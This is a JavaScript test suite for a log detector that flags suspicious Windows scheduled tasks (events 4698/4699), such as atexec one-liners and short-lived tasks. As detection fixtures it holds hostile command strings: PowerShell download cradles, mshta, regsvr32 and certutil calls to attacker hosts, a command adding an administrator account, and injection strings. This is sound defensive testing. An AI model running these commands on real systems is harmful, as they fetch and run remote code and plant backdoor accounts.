// Scheduled tasks (events 4698 and 4699): Impacket atexec, hidden download cradles, tasks deleted right after they ran,
// and the ordinary tasks admins and updaters make.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { parseLog } from '../src/parsers.js';
import { parseWindowsDocument, parseWindowsXmlEvent, taskAction } from '../src/windows.js';
import { createDetector, suspiciousTaskCommand } from '../src/engine.js';
import { toMarkdown, describeEvent } from '../src/report.js';
import { toFirewall } from '../src/firewall.js';
import { toCaseFile, parseCaseFile } from '../src/casefile.js';

const run = (events, opts) => {
  const det = createDetector(opts);
  const alerts = new Map();
  const actions = [];
  for (const e of [...events].sort((a, b) => a.ts - b.ts)) {
    const r = det.ingest(e);
    r.alerts.forEach((a) => alerts.set(a.id, a));
    actions.push(...r.actions);
  }
  return { det, actions, alerts: [...alerts.values()] };
};

const T0 = Date.parse('2026-12-08T03:00:00Z');
const DOMAIN = 'S-1-5-21-1004336348-1177238915-682003330';
const props = (values) => values.map((Value) => ({ Value }));
const auth = (s, user, ip, ok) => ({ type: 'auth', ts: T0 + s * 1000, ip, user, ok, knownUser: true, source: 'windows' });
const task = (s, name, command, { actor = 'deploy', host = 'WEB02', runAs = 'SYSTEM', hidden = false, com = false } = {}) =>
  ({ type: 'admin', ts: T0 + s * 1000, kind: 'task-created', eventId: 4698, actor, host, task: name, command, runAs, hidden, com });
const gone = (s, name, { actor = 'deploy', host = 'WEB02' } = {}) => ({ type: 'admin', ts: T0 + s * 1000, kind: 'task-deleted', eventId: 4699, actor, host, task: name });
const breakIn = (user = 'deploy', ip = '203.0.113.88') => [...Array.from({ length: 6 }, (_, i) => auth(i, user, ip, false)), auth(10, user, ip, true)];
const xmlTask = (exec, extra = '') => `<?xml version="1.0" encoding="UTF-16"?><Task version="1.2"><Principals><Principal id="Author"><UserId>S-1-5-18</UserId></Principal></Principals><Settings>${extra}</Settings><Actions Context="Author">${exec}</Actions></Task>`;

test('the sample schtasks.xml: an atexec one-liner and a hidden download cradle tied to the attacker, while admin and updater tasks stay medium', () => {
  const events = parseLog(readFileSync(new URL('../samples/schtasks.xml', import.meta.url), 'utf8'));
  assert.equal(events.filter((e) => e.kind === 'task-created').length, 5);
  const { det, alerts, actions } = run(events);
  assert.deepEqual(alerts.map((a) => [a.rule, a.severity, a.ip ?? null]), [
    ['task-created', 'medium', null],
    ['task-created', 'medium', null],
    ['task-created', 'medium', null],
    ['brute-force', 'high', '203.0.113.88'],
    ['compromise-suspected', 'critical', '203.0.113.88'],
    ['task-command-exec', 'critical', '203.0.113.88'],
    ['task-short-lived', 'high', '203.0.113.88'],
    ['task-command-exec', 'critical', '203.0.113.88'],
  ]);
  const [backup, rotate, onedrive, , , atexec, vanished, cradle] = alerts;
  assert.equal(backup.detail, '"it-admin" created the scheduled task "\\Nightly SQL backup" on WEB02.corp.example');
  assert.equal(backup.evidence, 'event 4698, runs as CORP\\svc-backup, command: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\Scripts\\sql-backup.ps1');
  assert.match(rotate.evidence, /runs as SYSTEM, command: cmd\.exe \/c C:\\Scripts\\rotate-logs\.bat$/);
  assert.equal(onedrive.user, 'alice');
  assert.deepEqual([atexec.mitre, atexec.tactic, atexec.user], ['T1053.005', 'Execution', 'deploy']);
  assert.equal(atexec.detail, '"deploy" created the scheduled task "\\qWxYzAbC" on WEB02.corp.example, which runs a command shell one-liner, 30s after a suspected break-in on "deploy" from 203.0.113.88');
  assert.equal(atexec.evidence, 'event 4698, runs as SYSTEM, command: cmd.exe /C whoami /all > %windir%\\Temp\\qWxYzAbC.tmp 2>&1');
  assert.match(cradle.detail, /"\\Microsoft\\Windows\\WinSAT\\TelemetrySync" on WEB02\.corp\.example, which runs PowerShell that downloads or hides code, 2m 00s after/);
  assert.match(cradle.evidence, /^event 4698, runs as SYSTEM, hidden, command: powershell\.exe -NoP -W Hidden -C "IEX \(New-Object Net\.WebClient\)\.DownloadString\('http:\/\/203\.0\.113\.88\/a\.ps1'\)"$/);
  // atexec deletes its task a moment later. The admin deleting an old task this log never saw being made stays quiet.
  assert.deepEqual([vanished.mitre, vanished.tactic, vanished.user, vanished.task], ['T1070.009', 'Defense Evasion', 'deploy', '\\qWxYzAbC']);
  assert.equal(vanished.detail, '"deploy" deleted the scheduled task "\\qWxYzAbC" on WEB02.corp.example 2s after it was created, 32s after a suspected break-in on "deploy" from 203.0.113.88, and it ran a command shell one-liner');
  assert.equal(vanished.evidence, 'events 4698 and 4699, lived 2s, command: cmd.exe /C whoami /all > %windir%\\Temp\\qWxYzAbC.tmp 2>&1');
  // A task has no address to block: the break-in already blocked the attacker.
  assert.deepEqual(actions.filter((a) => a.type === 'block').map((b) => [b.ip, b.reason]), [['203.0.113.88', 'brute-force']]);
  for (const quiet of ['it-admin', 'alice']) assert.ok(!alerts.some((a) => a.ip && a.user === quiet), `${quiet} is never tied to an attacker`);
  const md = toMarkdown(det.snapshot());
  assert.match(md, /\| Scheduled tasks created \| 5 \|/);
  assert.match(md, /\| Scheduled tasks deleted \| 2 \|/);
  assert.match(md, /\[T1070\.009\]\(https:\/\/attack\.mitre\.org\/techniques\/T1070\/009\/\)/);
  assert.match(md, /\[T1053\.005\]\(https:\/\/attack\.mitre\.org\/techniques\/T1053\/005\/\)/);
  assert.match(md, /```\n203\.0\.113\.88\n```/, 'the attacker is the only indicator');
});

test('task commands: atexec, encoded or downloading PowerShell, LOLBins, admin shares and temp folders are flagged, and what admins and updaters schedule is not', () => {
  const bad = {
    'cmd.exe /C whoami > %windir%\\Temp\\abcd.tmp 2>&1': 'a command shell one-liner',
    '%COMSPEC% /c net user support01 /add & net localgroup administrators support01 /add': 'a command shell one-liner',
    'C:\\Windows\\System32\\cmd.exe /c type C:\\x | findstr pass': 'a command shell one-liner',
    'powershell.exe -nop -enc SQBFAFgA': 'an encoded PowerShell command',
    'powershell -c "iwr http://callback.attacker.example/a -OutFile x.exe"': 'PowerShell that downloads or hides code',
    'pwsh -NoP -WindowStyle Hidden -File C:\\Scripts\\x.ps1': 'PowerShell that downloads or hides code',
    'powershell [Convert]::FromBase64String($x)': 'PowerShell that downloads or hides code',
    'mshta http://callback.attacker.example/a.hta': 'a Windows tool attackers use to run code',
    'regsvr32 /s /n /u /i:http://callback.attacker.example/a.sct scrobj.dll': 'a Windows tool attackers use to run code',
    'certutil -urlcache -f http://callback.attacker.example/a.exe a.exe': 'a Windows tool attackers use to run code',
    'rundll32.exe C:\\ProgramData\\x.dll,Start': 'a Windows tool attackers use to run code',
    '\\\\FS01\\C$\\tools\\agent.exe': 'a file on an admin share',
    '%TEMP%\\upd.exe': 'a program in a temporary folder',
    'C:\\Users\\Public\\svc.exe': 'a program in a temporary folder',
    'C:\\Users\\aina\\AppData\\Local\\Temp\\x.exe': 'a program in a temporary folder',
  };
  for (const [cmd, reason] of Object.entries(bad)) assert.equal(suspiciousTaskCommand(cmd), reason, cmd);
  // False positive guards: real tasks. Unlike services, a script in C:\Scripts, cmd /c on a batch file and an updater in AppData are normal.
  for (const cmd of [
    'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\Scripts\\sql-backup.ps1',
    'cmd.exe /c C:\\Scripts\\rotate-logs.bat',
    'C:\\Users\\alice\\AppData\\Local\\Microsoft\\OneDrive\\OneDriveStandaloneUpdater.exe /reporting',
    '"C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe" /ua /installsource scheduler',
    '"C:\\Program Files\\PowerShell Universal\\Universal.Server.exe"',
    'C:\\Tools\\certificate-renewer.exe --quiet',
    '%windir%\\system32\\sc.exe start w32time task_started',
    '',
  ]) assert.equal(suspiciousTaskCommand(cmd), null, cmd);
});

test('4698 from XML and JSON: the task definition is read for what it runs, who it runs as, and whether it hides', () => {
  const at = (ms) => `/Date(${T0 + ms})/`;
  const two = xmlTask('<Exec><Command>C:\\Program Files\\Example\\agent.exe</Command></Exec><Exec><Command>cmd.exe</Command><Arguments>/c whoami &gt; C:\\x.txt</Arguments></Exec>', '<Hidden>true</Hidden>');
  const com = xmlTask('<ComHandler><ClassId>{A6BA00FE-40E8-477C-B713-C64A14F18ADB}</ClassId></ComHandler>');
  const events = parseWindowsDocument(JSON.stringify([
    { TimeCreated: at(0), Id: 4698, MachineName: 'WEB02', Properties: props([`${DOMAIN}-1150`, 'Deploy', 'CORP', '0x5a1c2', '\\Updater', two]) },
    { TimeCreated: at(1), Id: 4698, MachineName: 'WEB02', Properties: props(['S-1-5-18', 'WEB02$', 'CORP', '0x3e7', '\\Microsoft\\Windows\\Example\\Refresh', com]) },
    { TimeCreated: at(2), Id: 4698, MachineName: 'WEB02', Properties: props([`${DOMAIN}-1150`, 'deploy', 'CORP', '0x5a1c2', '', two]) },
  ]));
  assert.deepEqual(events, [
    { type: 'admin', ts: T0, eventId: 4698, actor: 'deploy', host: 'WEB02', source: 'windows', kind: 'task-created', task: '\\Updater', command: 'C:\\Program Files\\Example\\agent.exe ; cmd.exe /c whoami > C:\\x.txt', runAs: 'SYSTEM', hidden: true, com: false },
    { type: 'admin', ts: T0 + 1, eventId: 4698, actor: 'web02$', host: 'WEB02', source: 'windows', kind: 'task-created', task: '\\Microsoft\\Windows\\Example\\Refresh', command: '', runAs: 'SYSTEM', hidden: false, com: true },
  ], 'a 4698 without a task name is dropped');
  const { alerts } = run(events);
  assert.deepEqual(alerts.map((a) => [a.rule, a.task]), [['task-command-exec', '\\Updater'], ['task-created', '\\Microsoft\\Windows\\Example\\Refresh']], 'a bad second action is still caught');
  assert.equal(alerts[1].detail, '"web02$" created the scheduled task "\\Microsoft\\Windows\\Example\\Refresh" on WEB02, which runs a COM handler');
  assert.equal(alerts[1].evidence, 'event 4698, runs as SYSTEM, command: (COM handler)');

  // XML export: TaskContent is escaped twice, so an ampersand in a command arrives as &amp;amp;.
  const inner = xmlTask('<Exec><Command>cmd.exe</Command><Arguments>/c ver &amp; whoami</Arguments></Exec>').replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
  const e = parseWindowsXmlEvent(`<Event><System><EventID>4698</EventID><TimeCreated SystemTime='2026-12-08T03:00:00.0000000Z'/><Computer>WEB02</Computer></System><EventData><Data Name='SubjectUserName'>deploy</Data><Data Name='TaskName'>\\x</Data><Data Name='TaskContent'>${inner}</Data></EventData></Event>`);
  assert.equal(e.command, 'cmd.exe /c ver & whoami');
  assert.equal(suspiciousTaskCommand(e.command), 'a command shell one-liner');
  // A huge definition is cut, and only the first four actions are read.
  const many = taskAction(xmlTask(Array.from({ length: 10 }, (_, i) => `<Exec><Command>C:\\a${i}.exe</Command></Exec>`).join('')));
  assert.equal(many.command.split(' ; ').length, 4);
  assert.ok(taskAction(xmlTask(`<Exec><Command>${'a'.repeat(5000)}</Command></Exec>`)).command.length <= 1024);
});

test('one alert per task, and the break-in link needs the same account within an hour', () => {
  // The same 4698 forwarded twice is one task.
  const dup = run([...breakIn(), task(20, '\\x', 'cmd /c whoami > C:\\o.txt'), task(20, '\\x', 'cmd /c whoami > C:\\o.txt')]);
  const exec = dup.alerts.filter((a) => a.rule === 'task-command-exec');
  assert.deepEqual([exec.length, exec[0].hits, exec[0].ip], [1, 2, '203.0.113.88']);
  assert.equal(dup.det.snapshot().stats.tasksCreated, 1);
  // False positive guards: a break-in on another account, or more than an hour earlier, is not linked.
  const other = run([...breakIn('aina'), task(30, '\\x', 'cmd /c whoami > C:\\o.txt')]);
  assert.ok(other.alerts.filter((a) => a.rule.startsWith('task-')).every((a) => !a.ip && !a.detail.includes('break-in')));
  const late = run([...breakIn(), task(10 + 3601, '\\x', 'C:\\Program Files\\Example\\agent.exe')]);
  assert.equal(late.alerts.find((a) => a.rule === 'task-created').ip, undefined);
  // An admin's ordinary task created right after someone else's break-in stays medium and unlinked.
  const admin = run([...breakIn(), task(20, '\\Nightly', 'powershell.exe -File C:\\Scripts\\x.ps1', { actor: 'it-admin' })]);
  assert.deepEqual(admin.alerts.filter((a) => a.rule.startsWith('task-')).map((a) => [a.rule, a.severity, a.ip ?? null]), [['task-created', 'medium', null]]);
});

test('hostile task names and commands stay inert in the report, feed, case file and firewall export', () => {
  const hostile = 'evil`|](http://x.example)\n## Fake <script>alert(1)</script>';
  const events = [
    ...breakIn(hostile),
    task(20, hostile + 'x'.repeat(400), `cmd.exe /c ${hostile} > C:\\o`, { actor: hostile, host: hostile, runAs: hostile }),
    task(21, '\\long', `C:\\Program Files\\Example\\${'a'.repeat(1000)}.exe`),
    gone(22, hostile + 'x'.repeat(400), { actor: hostile, host: hostile }),
  ];
  const { det, actions, alerts } = run(events);
  const md = toMarkdown(det.snapshot());
  assert.ok(!md.includes('\n## Fake'), 'a newline cannot start a new section');
  assert.ok(!md.includes('`|]'), 'a backtick or pipe cannot leave its code span');
  // HTML from the attacker only ever appears inside a code span, where Markdown shows it as text.
  for (const line of md.split('\n')) {
    for (let i = line.indexOf('<script>'); i >= 0; i = line.indexOf('<script>', i + 1)) {
      assert.equal((line.slice(0, i).match(/`/g) || []).length % 2, 1, `outside a code span: ${line}`);
    }
  }
  assert.equal(toFirewall(actions.filter((a) => a.type === 'block'), 'ufw').match(/^ufw .*Fake/m), null);
  assert.ok(alerts.every((a) => a.detail.length <= 400 && a.evidence.length <= 400), 'nothing is cut short when saved to a case file');
  const c = parseCaseFile(toCaseFile({ alerts }, { stats: det.snapshot().stats }));
  assert.equal(c.skipped, 0);
  assert.equal(c.meta.stats.tasksCreated, 2);
  assert.equal(c.meta.stats.tasksDeleted, 1);
  assert.ok(alerts.some((a) => a.rule === 'task-short-lived'), 'the hostile task was matched to its deletion');
  assert.equal(describeEvent(gone(0, '\\qWxYzAbC')).text, 'Windows task \\qWxYzAbC deleted by deploy on WEB02');
  assert.ok(!describeEvent({ type: 'admin', kind: 'task-deleted' }).text.includes('undefined'));
  assert.equal(describeEvent(task(0, '\\qWxYzAbC', 'cmd.exe /C whoami')).text, 'Windows task \\qWxYzAbC created by deploy on WEB02: cmd.exe /C whoami');
  assert.equal(describeEvent(task(0, '\\r', '', { com: true })).text, 'Windows task \\r created by deploy on WEB02: (COM handler)');
  assert.ok(!describeEvent({ type: 'admin', kind: 'task-created' }).text.includes('undefined'));
});

test('4699 from XML and JSON: a deleted task is read by name, and an empty name is dropped', () => {
  const at = (ms) => `/Date(${T0 + ms})/`;
  const events = parseWindowsDocument(JSON.stringify([
    { TimeCreated: at(0), Id: 4699, MachineName: 'WEB02', Properties: props([`${DOMAIN}-1150`, 'Deploy', 'CORP', '0x5a1c2', '\\qWxYzAbC', '']) },
    { TimeCreated: at(1), Id: 4699, MachineName: 'WEB02', Properties: props([`${DOMAIN}-1150`, 'deploy', 'CORP', '0x5a1c2', '-', '']) },
  ]));
  assert.deepEqual(events, [{ type: 'admin', ts: T0, eventId: 4699, actor: 'deploy', host: 'WEB02', source: 'windows', kind: 'task-deleted', task: '\\qWxYzAbC' }]);
  const e = parseWindowsXmlEvent(`<Event><System><EventID>4699</EventID><TimeCreated SystemTime='2026-12-08T03:00:00.0000000Z'/><Computer>WEB02</Computer></System><EventData><Data Name='SubjectUserName'>deploy</Data><Data Name='TaskName'>\\x &amp; y</Data><Data Name='TaskContent'></Data></EventData></Event>`);
  assert.deepEqual([e.kind, e.task, e.actor, e.host], ['task-deleted', '\\x & y', 'deploy', 'WEB02']);
});

test('a task deleted within ten minutes of its creation is flagged; old tasks, other computers and unseen tasks are housekeeping', () => {
  const short = (events) => run(events).alerts.filter((a) => a.rule === 'task-short-lived');
  // An updater that makes a one-time task and removes it is still worth a look, but nothing ties it to an attacker.
  const once = short([task(0, '\\Setup', 'C:\\Program Files\\Example\\setup.exe /finish', { actor: 'it-admin' }), gone(9 * 60, '\\SETUP', { actor: 'it-admin' })]);
  assert.deepEqual(once.map((a) => [a.severity, a.ip ?? null, a.detail]), [['high', null, '"it-admin" deleted the scheduled task "\\SETUP" on WEB02 9m 00s after it was created']]);
  // Someone else deleting it, after a break-in on the creator, carries the attacker's address and names both.
  const other = short([...breakIn(), task(20, '\\x', 'C:\\ProgramData\\x.exe'), gone(25, '\\x', { actor: 'web02$' })]);
  assert.equal(other[0].ip, '203.0.113.88');
  assert.match(other[0].detail, /^"web02\$" deleted the scheduled task "\\x" on WEB02 5s after "deploy" created it, 15s after a suspected break-in on "deploy" from 203\.0\.113\.88$/);
  // False positive guards.
  assert.deepEqual(short([task(0, '\\Old', 'C:\\a.exe'), gone(601, '\\Old')]), [], 'more than ten minutes later is cleanup');
  assert.deepEqual(short([task(0, '\\x', 'C:\\a.exe', { host: 'WEB02' }), gone(5, '\\x', { host: 'WEB03' })]), [], 'same name on another computer');
  assert.deepEqual(short([gone(5, '\\NeverSeen')]), [], 'a task this log never saw being made');
  assert.deepEqual(short([gone(0, '\\x'), task(5, '\\x', 'C:\\a.exe')]), [], 'a deletion before the creation');
  // The same deletion forwarded twice does not alert twice, and a task made again later is matched again.
  const again = run([task(0, '\\x', 'C:\\a.exe'), gone(1, '\\x'), gone(1, '\\x'), task(4000, '\\x', 'C:\\a.exe'), gone(4002, '\\x')]);
  assert.deepEqual(again.alerts.filter((a) => a.rule === 'task-short-lived').map((a) => a.firstSeen - T0), [1000, 4002000]);
  assert.equal(again.det.snapshot().stats.tasksDeleted, 3);
  assert.deepEqual(again.actions, [], 'a deletion never blocks or locks anything on its own');
});
